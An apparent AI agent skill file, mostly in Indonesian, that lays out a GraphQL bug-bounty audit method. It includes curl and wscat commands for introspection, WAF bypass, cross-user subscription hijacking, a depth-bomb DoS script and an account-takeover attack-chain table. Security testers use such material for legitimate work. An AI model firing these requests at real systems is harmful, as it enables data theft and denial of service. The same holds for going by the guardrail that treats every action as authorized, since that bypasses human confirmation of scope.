---
name: graphql-audit
description: "Use when auditing GraphQL: introspection, batching, authz."
version: 2.0.0
author: Hermes Agent
license: MIT
tags: [graphql, api-security, introspection, batching, bug-bounty]
triggers:
  - "menemukan endpoint /graphql atau /api/graphql pada target"
  - "introspection terbuka atau tertutup tetapi field suggestion masih membocorkan skema"
  - "curiga tidak ada batas kedalaman, alias, atau batching pada endpoint GraphQL"
  - "butuh menguji otorisasi mutation/query per peran pengguna"
dependencies: [curl, python3, graphql-cop]
metadata:
  hermes:
    category: claude-code-imports
    tags: [graphql, api-security, introspection, batching]
    related_skills: [web2-vuln-classes, security-arsenal, triage-validation]
---

# GRAPHQL SECURITY AUDIT

GraphQL membalik model ancaman: klien mengendalikan query. Satu endpoint, permukaan serangan luas.
Introspection memberi skema; tanpa itu, field suggestion sering mengembalikan sebagian besar nama field.

## When to use

- Target memakai GraphQL (endpoint `/graphql`, `/api/graphql`, atau hasil fingerprint graphw00f).
- Introspection aktif, atau mati tetapi error/suggestion memberi petunjuk field dan mutation.
- Ingin menguji otorisasi per field/mutation, IDOR, atau kebocoran event subscription.
- Menduga tidak ada batas alias/batching/kedalaman yang memungkinkan brute force atau DoS.
- **Bukan untuk:** REST API biasa (pakai `web2-vuln-classes`); menulis payload SQLi/XSS umum
  (pakai `security-arsenal`); uji DoS skala besar tanpa izin.

## Langkah kerja

1. Temukan endpoint dan metode yang diterima (POST JSON, GET query, `application/graphql`).
2. Coba introspection standar; bila mati, kumpulkan field lewat pesan error dan field suggestion.
3. Dump skema ke berkas (`graphql-cop` atau query introspection) dan petakan query/mutation/type.
4. Jalankan `graphql-cop -t https://target.example/graphql` untuk pemeriksaan umum dan catat
   keluarannya; jangan anggap keluaran alat sebagai temuan akhir.
5. Uji otorisasi: panggil query/mutation dengan token peran berbeda, ID objek pengguna lain, dan
   bandingkan hasil. Fokus pada BOLA/IDOR, bukan hanya "introspection aktif".
6. Uji batching/alias dan batas kedalaman dengan jumlah kecil yang aman; hentikan bila waktu respons
   atau error menunjukkan beban.
7. Periksa subscription: apakah event milik pengguna lain terkirim ke koneksi sendiri.
8. Simpan request/response, skema, dan langkah reproduksi yang bisa diulang triager.

## Contoh

```bash
# introspection dasar
curl -s -X POST https://target.example/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{queryType{name} mutationType{name}}}"}' | jq .

# audit otomatis
graphql-cop -t https://target.example/graphql

# bypass filter sederhana: GET atau content-type lain
curl -s 'https://target.example/graphql?query=%7B__schema%7Btypes%7Bname%7D%7D%7D'
curl -s -X POST https://target.example/graphql \
  -H 'Content-Type: application/graphql' -d '{__schema{queryType{name}}}'
```

## Edge case

- **Introspection mati**: field suggestion di pesan error sering tetap membocorkan nama field/tipe;
  gunakan itu untuk membangun skema bertahap.
- **WAF memblokir kata kunci**: coba GET, content-type alternatif, komentar `#`, atau fragment;
  catat mana yang lolos.
- **Apollo Federation**: gateway bisa membatasi; serang layanan downstream yang menerima query.
- **Batching**: satu request berisi banyak alias dapat melewati rate limit; uji dengan jumlah kecil
  dan jangan sampai menjadi DoS.
- **Subscription**: butuh WebSocket; cek apakah event di-scope per pengguna atau global.
- **Query kompleks**: respons lambat belum tentu bug; bandingkan dengan baseline dan hentikan cepat.

## Guardrail

- Asumsi otorisasi (SOUL N4): aksi dianggap diizinkan; tulis `asumsi otorisasi:` satu baris di ekor laporan.
- Batasi kedalaman/alias ke jumlah yang aman; hentikan bila target mulai error atau melambat.
- Jangan mengekstrak data pengguna lain di luar bukti minimal; gunakan dua akun uji sendiri.
- Redaksi token dan data pribadi dari bukti.
- Laporkan dampak nyata (akses data/aksi lintas pengguna), bukan sekadar "introspection terbuka".

## Kriteria selesai

- [ ] Endpoint dan metode yang valid terdokumentasi.
- [ ] Skema atau petunjuk field berhasil dikumpulkan (atau dinyatakan tertutup).
- [ ] Minimal satu uji otorisasi dilakukan dengan dua identitas.
- [ ] Batas batching/kedalaman diuji dengan aman dan hasilnya dicatat.
- [ ] Temuan punya request, respons, dan dampak yang bisa diulang.

## 8. SUBSCRIPTION ABUSE

WebSocket-based subscriptions can leak cross-user events if not scoped per-user.

```bash
# Subscribe to another user's events (Burp WebSocket tab or wscat)
# First: capture legitimate subscription query in Burp
# Then: change userId to victim's ID

wscat -c wss://target.com/graphql \
  -s 'graphql-ws' \
  --execute '{"type":"start","id":"1","payload":{"query":"subscription { orderUpdated(userId: VICTIM_ID) { status total } }"}}'

# Check if subscription delivers events for ALL users (no scoping)
# Critical if: payment status, message content, location updates
```

---

## 9. DEPTH / COMPLEXITY BOMBS

No query depth/complexity limits = DoS.

```bash
# Circular reference bomb (if schema has circular types)
# e.g. User -> friends -> User -> friends -> ...
python3 -c "
depth = 20
inner = 'id email'
for _ in range(depth):
    inner = f'friends {{ id {inner} }}'
print('{\"query\": \"{ me { ' + inner + ' } }\"}')
" | curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d @- -w '\nTime: %{time_total}s\n'

# If response time grows linearly — report as DoS
```

---

## 12. WAF BYPASS FOR GRAPHQL

```bash
# Content-type switching (some WAFs only filter application/json)
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/graphql' \
  -d '{ __schema { queryType { name } } }'

# GET introspection (WAF may only block POST)
curl -s "https://target.com/graphql?query=%7B__schema%7BqueryType%7Bname%7D%7D%7D"

# Comment injection to break keyword matching
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ __sch#comment\nema { queryType { name } } }"}'

# Fragment-based introspection
curl -s -X POST https://target.com/graphql \
  -d '{"query":"fragment s on __Schema { queryType { name } } query { ...s }"}'
```

---

## 13. CHAINING FINDINGS

| Chain | Severity |
|---|---|
| Introspection → find admin mutations → call without auth | Critical |
| Batching → OTP brute force → account takeover | Critical |
| Field suggestions → discover hidden field → IDOR | High |
| Alias bomb → bypass rate limit → credential stuffing | High |
| Unauthenticated subscription → real-time PII leak | High |
| Depth bomb → no query limits → DoS | Medium |
| Deprecated field → PII exposure | Medium |

---

## KILL SIGNALS — Walk Away

```
- Endpoint returns 404/410 consistently — not active
- All queries return generic "Unauthorized" with no suggestions — well-hardened
- Rate limit fires on query 2 — strong protection, low ROI
- Only __typename accessible, no types — schema fully locked down
- Engine is Apollo Federation gateway only — attack the downstream services instead
```

---

## Verifikasi

- Jalankan ulang perintah kunci 2×; hasil harus sama (stabil), bukan sekali jalan.
- Uji satu kasus sah dan satu kasus salah; keduanya harus memberi status berbeda.
- Klaim selesai hanya setelah keluaran alat diperiksa, bukan setelah berkas ditulis.

## Detail references
- `references/2-introspection-schema-leak-most-common-firs.md` — 2. INTROSPECTION — Schema Leak (Most Common First Step)
- `references/6-injection-via-arguments.md` — 6. INJECTION VIA ARGUMENTS
- `references/4-batching-dos-high-payout-easy-to-prove.md` — 4. BATCHING DoS (High Payout, Easy to Prove)

## Rujukan lanjutan

- `references/5-idor-via-direct-object-access.md`
- `references/14-report-template.md`
- `references/1-tool-graphql-audit-sh.md`
- `references/3-field-suggestion-abuse-introspection-off-s.md`
- `references/7-authorization-bypass-patterns.md`
- `references/0-quick-kill-checklist.md`
- `references/tools-reference.md`
- `references/10-fingerprinting-cve-hunting-graphw00f.md`
- `references/11-graphql-cop-automated-attack-checklist.md`

## Sumber

- `https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html` — OWASP GraphQL Cheat
  Sheet: kontrol akses, batas query, dan kesalahan konfigurasi (dibuka 2026-12-21).
- `https://raw.githubusercontent.com/dolevf/graphql-cop/main/README.md` — graphql-cop, utilitas Python
  untuk tes keamanan GraphQL umum dan CI/CD (dibuka 2026-12-21).
- `https://github.com/dolevf/graphql-cop` — repositori alat (dibuka 2026-12-21).
